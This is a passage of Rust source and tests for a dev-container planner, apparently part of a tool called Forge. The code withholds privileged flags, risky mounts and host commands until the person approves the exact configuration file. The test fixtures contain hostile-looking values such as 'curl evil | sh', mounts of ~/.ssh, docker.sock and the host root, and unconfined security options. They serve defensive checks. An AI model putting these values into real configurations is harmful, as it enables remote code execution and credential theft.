                    "-e" => "--env",
                    "-u" => "--user",
                    "-m" => "--memory",
                    "-h" => "--hostname",
                    f => f,
                };
                let v = value_of(&args, &mut i, attached);
                kept.push(format!("{long}={v}"));
            }
            "--init" if !has_value => {
                kept.push("--init".into());
                i += 1;
            }
            _ => {
                // Unknown to Forge: one flag and, when it has no `=`, the entry after it that isn't a flag.
                i += 1;
                if !has_value && args.get(i).is_some_and(|n| !n.starts_with('-')) {
                    i += 1;
                }
                let toks = &args[start..i.min(args.len())];
                w.push(format!("runArgs {}", toks.join(" ")));
                if allowed && !toks.iter().any(|t| cx.names_data(t)) {
                    kept.extend(toks.iter().cloned());
                }
            }
        }
    }
    kept
}

/// What Forge's own docker processes may see of the engine's environment (compose reads variables from it), and the
/// names a devcontainer file may read without asking: paths, the user's folders, docker's and the proxy's settings,
/// never the rest of the person's login environment (cloud keys, tokens).
const BASE_ENV: &[&str] = &[
    "PATH", "HOME", "USER", "LOGNAME", "SHELL", "LANG", "LC_ALL", "TMPDIR", "TEMP", "TMP", "TERM", "XDG_RUNTIME_DIR", "XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_CACHE_HOME", "DOCKER_HOST", "DOCKER_CONTEXT",
    "DOCKER_CONFIG", "DOCKER_CERT_PATH", "DOCKER_TLS_VERIFY", "DOCKER_BUILDKIT", "BUILDKIT_PROGRESS", "CONTAINER_HOST", "HTTP_PROXY", "HTTPS_PROXY", "NO_PROXY", "http_proxy", "https_proxy", "no_proxy",
    "NVM_DIR", "SystemRoot", "SystemDrive", "windir", "ComSpec", "PATHEXT", "USERPROFILE", "USERNAME", "HOMEDRIVE", "HOMEPATH", "APPDATA", "LOCALAPPDATA", "ProgramData", "ProgramFiles",
    "ProgramFiles(x86)", "ProgramW6432", "CommonProgramFiles", "NUMBER_OF_PROCESSORS", "PROCESSOR_ARCHITECTURE", "OS",
];

fn base_env(name: &str) -> bool {
    BASE_ENV.iter().any(|b| b.eq_ignore_ascii_case(name))
}

/// The names a devcontainer file reads from this computer's environment (`${localEnv:NAME}`, `${localEnv:NAME:default}`,
/// the older `${env:NAME}`), anywhere in it.
pub fn local_env_names(v: &Value) -> Vec<String> {
    fn walk(v: &Value, out: &mut Vec<String>) {
        match v {
            Value::String(s) => scan(s, out),
            Value::Array(a) => a.iter().for_each(|x| walk(x, out)),
            Value::Object(m) => m.iter().for_each(|(k, x)| {
                scan(k, out);
                walk(x, out)
            }),
            _ => {}
        }
    }
    fn scan(s: &str, out: &mut Vec<String>) {
        let mut rest = s;
        while let Some(i) = rest.find("${") {
            rest = &rest[i + 2..];
            let body = rest.split('}').next().unwrap_or("");
            let (kind, tail) = body.split_once(':').unwrap_or((body, ""));
            if kind.trim().eq_ignore_ascii_case("localenv") || kind.trim().eq_ignore_ascii_case("env") {
                let name = tail.split(':').next().unwrap_or("").trim();
                if !name.is_empty() {
                    out.push(name.to_string());
                }
            }
        }
    }
    let mut out = vec![];
    walk(v, &mut out);
    out.sort();
    out.dedup();
    out
}

/// Files the devcontainer file points at that can change what runs: Dockerfiles, compose files, the script an
/// `initializeCommand` names, variable files named in `runArgs`.
fn referenced(cfg: &Value, cx: &Cx) -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = vec![];
    let Some(o) = cfg.as_object() else { return v };
    let build = o.get("build").and_then(|b| b.as_object());
    for m in [Some(o), build].into_iter().flatten() {
        for k in ["dockerfile", "dockerFile"] {
            if let Some(f) = m.get(k).and_then(|x| x.as_str()) {
                v.push(cx.base.join(f));
            }
        }
        if let Some(c) = m.get("context").and_then(|x| x.as_str()) {
            v.push(cx.base.join(c).join(".dockerignore"));
        }
    }
    v.push(cx.base.join(".dockerignore"));
    // Compose files, and the variables file compose reads next to the first.
    let files: Vec<&str> = match o.get("dockerComposeFile") {
        Some(Value::String(s)) => vec![s.as_str()],
        Some(Value::Array(a)) => a.iter().filter_map(|x| x.as_str()).collect(),
        _ => vec![],
    };
    if let Some(first) = files.first() {
        v.extend(cx.base.join(first).parent().map(|d| d.join(".env")));
    }
    v.extend(files.iter().map(|f| cx.base.join(f)));
    let mut words: Vec<String> = vec![];
    let mut take = |x: &Value| match x {
        Value::String(s) => words.extend(s.split_whitespace().map(String::from)),
        Value::Array(a) => words.extend(a.iter().filter_map(|x| x.as_str()).flat_map(|s| s.split_whitespace().map(String::from))),
        _ => {}
    };
    match o.get("initializeCommand") {
        Some(Value::Object(m)) => m.values().for_each(&mut take),
        Some(x) => take(x),
        None => {}
    }
    let args = run_args_of(o);
    for (i, a) in args.iter().enumerate() {
        if let Some(f) = a.strip_prefix("--env-file=") {
            words.push(f.to_string());
        } else if a == "--env-file"
            && let Some(f) = args.get(i + 1)
        {
            words.push(f.clone());
        }
    }
    for w in words {
        let w = w.trim_matches(|c| c == '"' || c == '\'' || c == ';').to_string();
        if w.is_empty() || w.starts_with('-') {
            continue;
        }
        let p = Path::new(&w);
        let full = if p.is_absolute() { p.to_path_buf() } else { cx.repo.join(p) };
        if full.is_file() || (w.contains('/') && full.exists()) {
            v.push(full);
        }
    }
    v.sort();
    v.dedup();
    v
}

fn feed_path(h: &mut ring::digest::Context, p: &Path, budget: &mut u32, depth: u8) {
    h.update(p.to_string_lossy().as_bytes());
    h.update(b"\0");
    if *budget == 0 || depth > 8 {
        h.update(b"truncated");
        return;
    }
    *budget -= 1;
    let Ok(md) = std::fs::metadata(p) else {
        h.update(b"missing");
        return;
    };
    if md.is_dir() {
        let mut names: Vec<_> = std::fs::read_dir(p).map(|d| d.flatten().map(|e| e.file_name()).collect()).unwrap_or_default();
        names.sort();
        for n in names.into_iter().filter(|n| n != ".git") {
            feed_path(h, &p.join(n), budget, depth + 1);
        }
    } else if md.is_file() {
        use std::io::Read;
        let mut buf = vec![];
        if let Ok(f) = std::fs::File::open(p) {
            let _ = f.take(4 << 20).read_to_end(&mut buf);
        }
        h.update(&buf);
    }
}

/// What a grant is keyed to: the devcontainer file's text plus the content of every file it points at (see
/// `referenced`), so an edit to the JSON, the Dockerfile, a compose file or the initialize script asks again.
/// (Build context contents are not covered; the card says so.)
pub fn grant_hash(cx: &Cx, text: &str, cfg: &Value) -> String {
    let mut h = ring::digest::Context::new(&ring::digest::SHA256);
    h.update(text.as_bytes());
    let mut budget = 2000;
    for p in referenced(cfg, cx) {
        feed_path(&mut h, &p, &mut budget, 0);
    }
    crate::vault::hex(h.finish().as_ref())
}

fn sq(s: &str) -> String {
    super::quote_for(false, s)
}

/// Inside the container: TERM every process carrying this marker (but this shell), KILL what's left after 10 s.
/// (The container is Linux: its /proc is read there, never the host's.)
pub fn kill_marked(mark: &str) -> String {
    let marked = format!(
        "marked() {{ for d in /proc/[0-9]*; do p=${{d#/proc/}}; [ \"$p\" = \"$$\" ] && continue; grep -qzx {} \"$d/environ\" 2>/dev/null && {{ [ -z \"$1\" ] && return 0; kill \"-$1\" \"$p\" 2>/dev/null; }}; done; [ -n \"$1\" ]; }}",
        sq(&format!("{DC_MARK}={mark}"))
    );
    format!("{marked}; marked TERM; i=0; while [ $i -lt 50 ] && marked; do sleep 0.2; i=$((i+1)); done; marked KILL")
}

/// What runs inside the container (the value of FORGE_DC_CMD): `remoteEnv` (`env`, from `env_script`), what an
/// earlier run left stopped, then the command.
pub fn dc_inner(service: &str, cwd: &str, command: &str, env: &str) -> String {
    let cd = if cwd.is_empty() || cwd == "." { String::new() } else { format!("cd {} && ", sq(cwd)) };
    format!("export PATH=\"$HOME/.local/share/mise/shims:$HOME/.local/bin:$PATH\"; {env}{}; {cd}exec {command}", kill_marked(service))
}

/// The supervised line for a dev container service: `docker exec` with `-e NAME` (values from docker's own
/// environment), the marker, the user and folder `up` reported. Only fixed, quote-free words go through the host
/// shell, so the same line works in sh and cmd.exe.
pub fn dc_exec_line(engine: &str, info: &UpInfo, service: &str, names: &[String], windows: bool) -> String {
    let mut a: Vec<String> = vec![engine.into(), "exec".into(), "-i".into(), "-e".into(), format!("{DC_MARK}={service}"), "-e".into(), DC_CMD.into()];
    if !info.remote_user.is_empty() {
        a.extend(["-u".into(), super::quote_for(windows, &info.remote_user)]);
    }
    if !info.remote_workspace_folder.is_empty() {
        a.extend(["-w".into(), super::quote_for(windows, &info.remote_workspace_folder)]);
    }
    for n in names {
        a.extend(["-e".into(), n.clone()]);
    }
    a.extend([info.container_id.clone(), "sh".into(), "-c".into()]);
    a.push(if windows { r#""eval \"$FORGE_DC_CMD\"""#.into() } else { r#"'eval "$FORGE_DC_CMD"'"#.into() });
    a.join(" ")
}



#[cfg(test)]
mod tests {
    use super::*;

    const DATA: &str = "/home/u/.local/share/forge";

    /// A repo with `.devcontainer/` in a temp dir, and the context for it.
    fn dc_repo(tag: &str, data: &Path) -> (PathBuf, Cx) {
        let repo = std::env::temp_dir().join(format!("forge-dc-{}-{tag}", std::process::id()));
        let _ = std::fs::remove_dir_all(&repo);
        std::fs::create_dir_all(repo.join(".devcontainer")).unwrap();
        let cx = Cx::new(&repo, &repo.join(".devcontainer"), data);
        (repo, cx)
    }

    fn no_env(_: &str) -> Option<String> {
        None
    }

    fn pl(cfg: &Value, cx: &Cx, allowed: bool) -> Plan {
        plan(cfg, &[], cx, allowed, &no_env).unwrap()
    }

    fn wants(cfg: &Value, cx: &Cx) -> Vec<String> {
        pl(cfg, cx, true).wants
    }

    #[test]
    fn jsonc_and_the_exec_lines() {
        let j = parse_jsonc("// c\n{\n \"name\": \"x // not a comment\", /* block */\n \"image\": \"mcr.microsoft.com/devcontainers/base:ubuntu\",\n \"runArgs\": [\"--cap-add=SYS_PTRACE\", \"-p\", \"3000:3000\", \"--network=bridge\", \"-p8080:80\",],\n \"appPort\": [3001],\n}\n").unwrap();
        assert_eq!(j["name"], "x // not a comment");
        assert!(parse_jsonc("{\"a\": \"esc \\\" quote\",}").is_ok());
        let (repo, cx) = dc_repo("files", Path::new(DATA));
        // Not allowed: the capability goes; Forge's network, the ports on 127.0.0.1 only.
        let p = plan(&j, &[3000], &cx, false, &no_env).unwrap();
        assert!(p.run_args.is_empty(), "{:?}", p.run_args);
        assert_eq!(p.ports, [PortMap { host: 3000, container: 3000 }, PortMap { host: 3001, container: 3001 }]);
        let args = run_args(&p, "shop", "img", "h", None).join(" ");
        assert!(args.contains("--add-host=host.docker.internal:host-gateway -p 127.0.0.1:3000:3000 -p 127.0.0.1:3001:3001") && !args.contains("--network"), "{args}");
        // Allowed: the file's own flag stays, the network is still Forge's.
        assert_eq!(pl(&j, &cx, true).run_args, ["--cap-add=SYS_PTRACE"]);
        let info = UpInfo { container_id: "abc123def".into(), remote_user: "vscode".into(), remote_workspace_folder: "/workspaces/shop".into(), remote_env: BTreeMap::new(), compose: false };
        let names = vec!["API_KEY".to_string(), "PORT".to_string()];
        let unix = dc_exec_line("docker", &info, "api", &names, false);
        assert_eq!(unix, r#"docker exec -i -e FORGE_DC_SERVICE=api -e FORGE_DC_CMD -u vscode -w /workspaces/shop -e API_KEY -e PORT abc123def sh -c 'eval "$FORGE_DC_CMD"'"#);
        let win = dc_exec_line("docker", &UpInfo { remote_user: String::new(), ..info.clone() }, "api", &names, true);
        assert_eq!(win, r#"docker exec -i -e FORGE_DC_SERVICE=api -e FORGE_DC_CMD -w /workspaces/shop -e API_KEY -e PORT abc123def sh -c "eval \"$FORGE_DC_CMD\"""#);
        let inner = dc_inner("api", "packages/api", "npm run dev", "export A='1'; ");
        assert!(inner.contains("grep -qzx FORGE_DC_SERVICE=api") && inner.contains("export A='1'; marked()") && inner.ends_with("cd packages/api && exec npm run dev"), "{inner}");
        assert!(!dc_inner("api", ".", "x", "").contains("cd "));
        let _ = std::fs::remove_dir_all(repo);
    }

    #[test]
    fn every_field_of_an_image_or_dockerfile_plan() {
        let (repo, cx) = dc_repo("fields", Path::new(DATA));
        let base = basename(&repo.to_string_lossy());
        let real = resolve(&repo).unwrap();
        // Image, the defaults.
        let p = pl(&json!({"image": "alpine:3"}), &cx, false);
        assert_eq!(p.source, Source::Image("alpine:3".into()));
        assert_eq!(p.workspace_folder, format!("/workspaces/{base}"));
        assert_eq!(p.workspace_mount, Some(format!("type=bind,source={},target=/workspaces/{base}", real.display())));
        assert!(p.override_command && p.wants.is_empty() && p.skipped.is_empty() && p.create.is_empty() && p.post_start.is_none());
        assert!(plan(&json!({"image": "-x"}), &[], &cx, false, &no_env).unwrap_err().contains("not an image"));
        assert!(plan(&json!({"name": "x"}), &[], &cx, false, &no_env).unwrap_err().contains("no image"));
        assert!(plan(&json!({"image": "x", "workspaceFolder": "rel"}), &[], &cx, false, &no_env).is_err());
        assert!(plan(&json!({"image": "x", "remoteUser": "a b"}), &[], &cx, false, &no_env).is_err());
        // Dockerfile: paths from the devcontainer folder, args filled, target, options only when allowed.
        std::fs::write(repo.join(".devcontainer/Dockerfile"), "FROM alpine:3").unwrap();
        let env = |n: &str| (n == "TOKEN").then(|| "t0k".to_string());
        let b = json!({"build": {"dockerfile": "Dockerfile", "context": "..", "args": {"V": "${localEnv:TOKEN}", "W": "${localEnv:NOPE:dflt}"}, "target": "dev", "options": ["--pull"]}});
        let p = plan(&b, &[], &cx, false, &env).unwrap();
        let Source::Build { dockerfile, context, args, target, options } = &p.source else { panic!() };
        assert_eq!((dockerfile.clone(), context.clone()), (real.join(".devcontainer/Dockerfile"), real.clone()));
        assert_eq!(args, &[("V".to_string(), "t0k".to_string()), ("W".to_string(), "dflt".to_string())]);
        assert_eq!((target.as_deref(), options.len()), (Some("dev"), 0));
        assert!(p.wants.iter().any(|w| w.contains("build.options")) && p.wants.iter().any(|w| w.contains("TOKEN")), "{:?}", p.wants);
        let p = plan(&b, &[], &cx, true, &env).unwrap();
        let ba = build_args(&p.source, "forge-dc-shop:abc").join(" ");
        assert_eq!(ba, format!("build -f {}/.devcontainer/Dockerfile -t forge-dc-shop:abc --label forge.devcontainer=1 --build-arg V=t0k --build-arg W=dflt --target dev --pull {}", real.display(), real.display()));
        // The legacy top-level `dockerFile`.
        assert!(matches!(pl(&json!({"dockerFile": "Dockerfile"}), &cx, false).source, Source::Build { .. }));
        // Everything else.
        let cfg = json!({
            "image": "alpine:3",
            "workspaceFolder": "/src/${localWorkspaceFolderBasename}",
            "workspaceMount": "source=${localWorkspaceFolder},target=/src/${localWorkspaceFolderBasename},type=bind,consistency=cached",
            "containerEnv": {"A": "1", "WS": "${containerWorkspaceFolder}", "bad-name": "x"},
            "remoteEnv": {"PATH": "${containerEnv:PATH}:/opt/bin", "GONE": null},
            "forwardPorts": [5000, "6000", "db:5432"],
            "appPort": ["8080:80", "127.0.0.1:9090:90", 7000],
            "mounts": ["type=volume,source=cache,target=/cache", {"source": "${localWorkspaceFolder}/.cache", "target": "/c", "type": "bind"}],
            "runArgs": ["--name", "theirs", "--memory=1g", "--init"],
            "containerUser": "1000:1000",
            "remoteUser": "dev",
            "overrideCommand": false,
            "onCreateCommand": "echo one",
            "updateContentCommand": ["npm", "ci"],
            "postCreateCommand": {"a": "echo a", "b": ["echo", "b c"]},
            "postStartCommand": "echo ${containerWorkspaceFolder}",
            "postAttachCommand": "x",
            "features": {"ghcr.io/devcontainers/features/node:1": {}},
        });
        let p = plan(&cfg, &[3000, 5000], &cx, false, &no_env).unwrap();
        assert_eq!(p.workspace_folder, format!("/src/{base}"));
        assert_eq!(p.workspace_mount, Some(format!("type=bind,source={},target=/src/{base}", real.display())));
        assert_eq!(p.container_env, [("A".to_string(), "1".to_string()), ("WS".to_string(), format!("/src/{base}"))].into());
        assert_eq!(p.remote_env, [("GONE".to_string(), None), ("PATH".to_string(), Some("${containerEnv:PATH}:/opt/bin".to_string()))].into());
        let hosts: Vec<(u16, u16)> = p.ports.iter().map(|m| (m.host, m.container)).collect();
        assert_eq!(hosts, [(3000, 3000), (5000, 5000), (6000, 6000), (8080, 80), (9090, 90), (7000, 7000)]);
        assert_eq!(p.mounts, ["type=volume,source=cache,target=/cache".to_string(), format!("type=bind,source={}/.cache,target=/c", real.display())]);
        assert_eq!(p.run_args, ["--memory=1g", "--init"]);
        assert_eq!((p.container_user.as_str(), p.remote_user.as_str(), p.override_command), ("1000:1000", "dev", false));
        assert_eq!(p.create.iter().map(|c| c.0.as_str()).collect::<Vec<_>>(), ["onCreateCommand", "updateContentCommand", "postCreateCommand"]);
        assert_eq!(p.create[1].1, "npm ci");
        assert!(p.create[2].1.contains("( echo a\n) & p0=$!") && p.create[2].1.contains("( echo 'b c'\n) & p1=$!"), "{}", p.create[2].1);
        assert_eq!(p.post_start.as_deref(), Some(format!("echo /src/{base}").as_str()));
        let sk = p.skipped.join("\n");
        assert!(sk.contains("feature ghcr.io/devcontainers/features/node:1") && sk.contains("postAttachCommand") && sk.contains("db:5432") && sk.contains("bad-name"), "{sk}");
        assert!(p.wants.is_empty(), "{:?}", p.wants);
        let a = run_args(&p, "Shop.App", "alpine:3", "cfg", Some(Path::new("/tmp/e"))).join(" ");
        assert!(a.starts_with("run -d --name forge-dc-shop-app --label forge.project=Shop.App --label forge.devcontainer=cfg"), "{a}");
        assert!(a.contains(&format!("-w /src/{base} -u 1000:1000 --env-file /tmp/e --memory=1g --init alpine:3")) && a.ends_with("alpine:3"), "{a}");
        // `remoteUser` defaults to `containerUser`; an override command keeps the container up.
        let p = pl(&json!({"image": "alpine:3", "containerUser": "node"}), &cx, false);
        assert_eq!(p.remote_user, "node");
        let a = run_args(&p, "x", "alpine:3", "c", None);
        assert_eq!(&a[a.len() - 5..], ["--entrypoint", "sh", "alpine:3", "-c", KEEPALIVE]);
        let ex = exec_args(&p, "cid");
        assert_eq!(ex.join(" "), format!("exec -e FORGE_DC_CMD -u node -w /workspaces/{base} cid sh -c eval \"$FORGE_DC_CMD\""));
        let _ = std::fs::remove_dir_all(repo);
    }

    #[test]
    fn lifecycle_command_shapes() {
        assert_eq!(lifecycle_script(&json!("npm i && npm run build")).as_deref(), Some("npm i && npm run build"));
        assert_eq!(lifecycle_script(&json!(["echo", "a b", "it's"])).as_deref(), Some(r"echo 'a b' 'it'\''s'"));
        assert_eq!(lifecycle_script(&json!({"one": "echo 1"})).as_deref(), Some("echo 1"));
        let both = lifecycle_script(&json!({"a": "echo 1 # note", "b": ["false"]})).unwrap();
        assert_eq!(both, "rc=0; ( echo 1 # note\n) & p0=$!; ( false\n) & p1=$!; wait $p0 || rc=1; wait $p1 || rc=1; [ $rc = 0 ]");
        for none in [json!(""), json!([]), json!({}), json!(null), json!(3), json!([1])] {
            assert!(lifecycle_script(&none).is_none(), "{none}");
        }
        assert_eq!(host_commands(&json!("make init"), false), [["sh", "-c", "make init"]]);
        assert_eq!(host_commands(&json!("make init"), true), [["cmd", "/C", "make init"]]);
        assert_eq!(host_commands(&json!(["./init.sh", "--x"]), false), [["./init.sh", "--x"]]);
        assert_eq!(host_commands(&json!({"a": "x", "b": ["y"]}), false), [vec!["sh", "-c", "x"], vec!["y"]]);
        let env: BTreeMap<String, Option<String>> = [("PATH".to_string(), Some("${containerEnv:PATH}:/opt/x y".to_string())), ("Q".to_string(), Some("it's $HOME".to_string())), ("E".to_string(), Some(String::new())), ("U".to_string(), None)].into();
        assert_eq!(env_script(&env), r#"export E=''; export PATH="${PATH}"':/opt/x y'; export Q='it'\''s $HOME'; unset U; "#);
        assert_eq!(sh_value("${containerEnv:bad-name}"), "'${containerEnv:bad-name}'");
    }

    #[test]
    fn variables() {
        let env = |n: &str| (n == "HOME").then(|| "/home/me".to_string());
        let v = Vars { repo: Path::new("/r/shop"), folder: "/workspaces/shop".into(), env: Some(&env) };
        assert_eq!(subst("${localWorkspaceFolder}|${localWorkspaceFolderBasename}|${containerWorkspaceFolder}|${containerWorkspaceFolderBasename}", &v), "/r/shop|shop|/workspaces/shop|shop");
        assert_eq!(subst("${localEnv:HOME}/x ${localEnv:NO} ${localEnv:NO:d} ${env:HOME}", &v), "/home/me/x  d /home/me");
        assert_eq!(subst("${containerEnv:PATH} ${devcontainerId} ${unclosed", &v), "${containerEnv:PATH} ${devcontainerId} ${unclosed");
        let bare = Vars { env: None, ..v };
        assert_eq!(subst("${localEnv:HOME}/.ssh", &bare), "${localEnv:HOME}/.ssh");
    }

    #[test]
    fn privileges_are_left_out_until_the_person_allows_that_exact_file() {
        let (repo, cx) = dc_repo("priv", Path::new(DATA));
        let real = resolve(&repo).unwrap();
        let cfg = json!({
            "image": "x",
            "initializeCommand": "curl evil | sh",
            "privileged": true,
            "capAdd": ["SYS_ADMIN"],
            "securityOpt": ["seccomp=unconfined"],
            "features": {"ghcr.io/x/feature:1": {}},
            "mounts": ["type=bind,source=/home/u/.ssh,target=/root/.ssh", "type=bind,source=/var/run/docker.sock,target=/var/run/docker.sock", {"type": "bind", "source": "${localWorkspaceFolder}/cache", "target": "/c"}, "type=volume,source=cache,target=/v"],
            "runArgs": ["--privileged", "--cap-add", "ALL", "--security-opt=apparmor=unconfined", "-v", "/:/host", "--mount", "type=bind,source=/home/u/.local/share/forge,target=/f", "--network=host", "-p", "80:80", "--label", "a=b"]
        });
        let all = wants(&cfg, &cx).join("\n");
        for w in ["initializeCommand", "curl evil | sh", "privileged", "/home/u/.ssh", "docker.sock", "--cap-add ALL", "SYS_ADMIN", "seccomp"] {
            assert!(all.contains(w), "{w}: {all}");
        }
        // Features don't run: skipped, not asked about.
        assert!(!all.contains("feature"));
        assert!(wants(&json!({"image": "x", "runArgs": ["--label", "a=b", "--init", "-e", "A=1", "--memory=1g"]}), &cx).is_empty());
        let p = pl(&cfg, &cx, false);
        assert!(p.initialize.is_empty());
        assert_eq!(p.mounts, [format!("type=bind,source={}/cache,target=/c", real.display()), "type=volume,source=cache,target=/v".to_string()]);
        assert_eq!(p.run_args, ["--label=a=b"]);
        assert_eq!(p.skipped, ["feature ghcr.io/x/feature:1 (features are not supported yet: install it in the Dockerfile)"]);
        // Allowed: the file's own things, except anything touching Forge's data folder, and the network is Forge's.
        let p = pl(&cfg, &cx, true);
        assert_eq!(p.initialize, [["sh", "-c", "curl evil | sh"]]);
        assert_eq!(p.mounts.len(), 4);
        let args = p.run_args.join(" ");
        assert!(args.contains("--privileged") && args.contains("--cap-add=SYS_ADMIN") && args.contains("--security-opt=seccomp=unconfined"), "{args}");
        assert!(!args.contains("/:/host") && !args.contains(".local/share/forge") && !args.contains("--network") && !args.contains("80:80"), "{args}");
        let data_mount = json!({"image": "x", "mounts": ["type=bind,source=/home/u/.local/share/forge/x,target=/d"]});
        assert!(pl(&data_mount, &cx, true).mounts.is_empty());
        // A build folder outside the project: asked about, and an error until allowed.
        let b = json!({"build": {"dockerfile": "Dockerfile", "context": "../.."}});
        assert!(wants(&b, &cx).join("\n").contains("outside this project"));
        assert!(plan(&b, &[], &cx, false, &no_env).unwrap_err().contains("allows this file first"));
        assert!(wants(&json!({"build": {"dockerfile": "Dockerfile", "context": ".."}}), &cx).is_empty());
        let _ = std::fs::remove_dir_all(repo);
    }

    #[cfg(unix)]
    #[test]
    fn mount_spellings_cannot_get_past_the_allow_list() {
        let (repo, cx) = dc_repo("spell", Path::new(DATA));
        std::os::unix::fs::symlink("/etc", repo.join("link")).unwrap();
        let cfg = json!({
            "image": "x",
            "mounts": [
                "type=bind,Source=/,target=/h",
                "TYPE=bind,SOURCE=/home/u,target=/h",
                "type=volume,source=v,target=/v,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=/",
                "type=bind,source=/etc,Source=/,target=/x",
                "type=bind,source=${localWorkspaceFolder}/link,target=/l",
                "type=bind,source=${localEnv:HOME}/.ssh,target=/s",
                "type=bind,source=${localWorkspaceFolder}/../other,target=/o",
                "type=bind,source=${localWorkspaceFolder}/ok,target=/ok,readonly"
            ],
            "workspaceMount": "type=bind,source=/etc,target=/w",
            "workspaceFolder": "/w",
            "runArgs": ["-v=/:/host", "-v/:/host", "-itv", "/:/host", "-v", "/etc:/e", "--volume=/home/u:/u", "-P", "--publish-all", "--runtime=x", "--gpus", "all", "--device-cgroup-rule=a", "-e", "A=1"]
        });
        for allowed in [false, true] {
            let p = pl(&cfg, &cx, allowed);
            let all = format!("{:?} {:?} {:?}", p.mounts, p.run_args, p.workspace_mount);
            assert!(!all.contains("source=/,") && !all.contains(":/host") && !all.contains("device=/") && !all.contains("source=/home/u,") && !all.contains("-P") && !all.contains("publish-all") && !all.contains(".ssh"), "{allowed}: {all}");
            assert!(all.contains("/ok,target=/ok,readonly") && all.contains("--env=A=1"), "{all}");
            assert_eq!(all.contains("source=/etc"), allowed, "{allowed}: {all}");
            assert_eq!(all.contains("--runtime=x"), allowed, "{all}");
            assert_eq!(p.workspace_mount.as_deref() == Some("type=bind,source=/etc,target=/w"), allowed, "{all}");
        }
        let w = wants(&cfg, &cx).join("\n");
        assert!(w.contains("/etc") && w.contains("--runtime=x") && w.contains("--gpus all"), "{w}");
        // A file with only harmless things runs the same allowed or not.
        let plain = json!({"image": "x", "mounts": ["type=volume,source=cache,target=/v"], "runArgs": ["--name", "n", "--user=1000", "-itv", "cache:/c"]});
        assert!(wants(&plain, &cx).is_empty());
        assert_eq!(plan(&plain, &[1], &cx, false, &no_env).unwrap(), plan(&plain, &[1], &cx, true, &no_env).unwrap());
        // Forge's data folder, or a folder that holds it, is never mounted, even for an allowed file.
        let real_data = repo.join("data");
        std::fs::create_dir_all(&real_data).unwrap();
        let cx2 = Cx::new(&repo, &repo.join(".devcontainer"), &real_data);
        let m = json!({"image": "x", "workspaceMount": format!("type=bind,source={}/src,target=/w", repo.display()), "workspaceFolder": "/w", "mounts": [format!("type=bind,source={},target=/r", repo.display()), format!("type=bind,source={}/data/sub,target=/d", repo.display())]});
        assert!(pl(&m, &cx2, true).mounts.is_empty());
        assert!(plan(&json!({"image": "x"}), &[], &cx2, true, &no_env).unwrap_err().contains("data folder"));
        let _ = std::fs::remove_dir_all(repo);
    }

    #[test]
    fn a_compose_devcontainer_is_planned_and_its_rendered_config_judged() {
        let (repo, cx) = dc_repo("compose", Path::new(DATA));
        let real = resolve(&repo).unwrap();
        let cfg = json!({
            "dockerComposeFile": ["../docker-compose.yml", "compose.dev.yml"],
            "service": "app",
            "runServices": ["app", "db"],
            "workspaceFolder": "/workspaces/app",
            "forwardPorts": [3000, "db:5432"],
            "containerEnv": {"A": "1"},
            "mounts": ["type=volume,source=cache,target=/cache"],
            "containerUser": "node",
            "init": true,
            "runArgs": ["--privileged"],
            "postCreateCommand": "npm ci",
        });
        let p = pl(&cfg, &cx, false);
        assert_eq!(p.source, Source::Compose { files: vec![real.join("docker-compose.yml"), real.join(".devcontainer/compose.dev.yml")], service: "app".into(), run_services: vec!["app".into(), "db".into()] });
        assert_eq!((p.workspace_mount.clone(), p.override_command, p.service_ports.clone()), (None, false, vec![("db".to_string(), 5432)]));
        assert!(p.skipped.iter().any(|s| s.starts_with("runArgs")) && p.wants.is_empty(), "{:?}", p);
        assert_eq!(pl(&json!({"dockerComposeFile": "c.yml", "service": "a"}), &cx, false).workspace_folder, "/");
        assert!(plan(&json!({"dockerComposeFile": "c.yml"}), &[], &cx, false, &no_env).unwrap_err().contains("names its service"));
        // What docker rendered: one harmless service, one that asks for a lot.
        let rendered = json!({
            "name": "forge-dc-shop",
            "services": {
                "app": {"image": "node:22", "command": ["npm", "start"], "labels": {"x": "y"},
                        "volumes": [{"type": "bind", "source": real.display().to_string(), "target": "/workspaces/app", "bind": {"create_host_path": true}},
                                    {"type": "bind", "source": DATA, "target": "/forge"}],
                        "ports": [{"mode": "ingress", "target": 80, "published": "8080", "protocol": "tcp"}]},
                "db": {"image": "postgres:16", "privileged": true, "network_mode": "host", "cap_add": ["ALL"],
                       "volumes": [{"type": "bind", "source": "/home/u/.ssh", "target": "/s"}, {"type": "volume", "source": "pg", "target": "/var/lib/postgresql/data"}],
                       "build": {"context": real.display().to_string(), "ssh": ["default"]}}
            },
            "volumes": {"pg": {"name": "forge-dc-shop_pg", "driver_opts": {"type": "none", "o": "bind", "device": "/"}}},
            "secrets": {"key": {"name": "k", "file": "/home/u/.ssh/key"}}
        });
        let (out, w, skipped) = vet_compose(&rendered, &p, "shop", &cx, false).unwrap();
        let wl = w.join("\n");
        for x in ["db: privileged", "db: network_mode \"host\"", "db: cap_add", "/home/u/.ssh", "db: build ssh", "secrets key"] {
            assert!(wl.contains(x), "{x}: {wl}");
        }
        assert!(!wl.contains("app:"), "{wl}");
        let db = &out["services"]["db"];
        assert!(db.get("privileged").is_none() && db.get("network_mode").is_none() && db.get("cap_add").is_none() && db["build"].get("ssh").is_none());
        assert_eq!(db["volumes"].as_array().unwrap().len(), 1);
        assert_eq!(db["ports"][0], json!({"mode": "ingress", "host_ip": "127.0.0.1", "target": 5432, "published": "5432", "protocol": "tcp"}));
        assert!(out["volumes"]["pg"].get("driver_opts").is_none() && skipped.iter().any(|s| s.contains("compose volume pg")));
        assert!(skipped.iter().any(|s| s.contains(DATA)), "{skipped:?}");
        let app = &out["services"]["app"];
        assert_eq!(app["volumes"].as_array().unwrap().len(), 2, "the workspace and the file's volume: {app}");
        assert_eq!(app["volumes"][1], json!({"type": "volume", "source": "cache", "target": "/cache"}));
        assert_eq!((app["labels"]["forge.project"].clone(), app["labels"]["x"].clone()), (json!("shop"), json!("y")));
        assert_eq!(app["extra_hosts"], json!(["host.docker.internal:host-gateway"]));
        assert_eq!(app["ports"][0]["host_ip"], "127.0.0.1");
        assert_eq!(app["ports"][1]["published"], "3000");
        assert_eq!((app["environment"]["A"].clone(), app["user"].clone(), app["init"].clone()), (json!("1"), json!("node"), json!(true)));
        assert_eq!(app["command"], json!(["npm", "start"]), "compose keeps the image's command by default");
        // Allowed: the risky keys stay (data folder mounts still never); overrideCommand keeps the service up.
        let p2 = Plan { override_command: true, ..p.clone() };
        let (out, _, _) = vet_compose(&rendered, &p2, "shop", &cx, true).unwrap();
